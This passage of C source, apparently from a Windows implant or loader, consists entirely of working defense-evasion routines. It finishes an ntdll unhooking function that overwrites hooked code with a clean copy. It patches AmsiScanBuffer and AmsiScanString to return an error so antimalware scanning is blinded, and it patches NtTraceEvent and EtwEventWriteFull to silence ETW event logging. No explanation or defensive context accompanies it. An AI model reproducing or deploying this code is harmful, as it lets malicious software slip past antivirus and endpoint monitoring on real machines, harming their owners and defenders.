                if (VirtualProtect(dst, s->Misc.VirtualSize, PAGE_EXECUTE_READWRITE, &o)) {
                    CopyMemory(dst, clean + s->VirtualAddress, s->Misc.VirtualSize);
                    VirtualProtect(dst, s->Misc.VirtualSize, o, &o);
                }
            }
        }
    }
    UnmapViewOfFile(clean);
    CloseHandle(hm);
    CloseHandle(hf);
}

void _patch_amsi() {
    HMODULE a = LoadLibraryW(L"amsi.dll");
    if (!a) return;
    const BYTE b[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    _patch_bytes((void*)GetProcAddress(a, "AmsiScanBuffer"), b, 6);
    _patch_bytes((void*)GetProcAddress(a, "AmsiScanString"), b, 6);
}

void _harden() {
    _unhook_ntdll();
    _patch_amsi();
    HMODULE n = GetModuleHandleW(L"ntdll.dll");
    if (n) {
        const BYTE z[] = { 0x31, 0xC0, 0xC3 };
        _patch_bytes((void*)GetProcAddress(n, "NtTraceEvent"), z, 3);
        _patch_bytes((void*)GetProcAddress(n, "EtwEventWriteFull"), z, 3);
    }
}
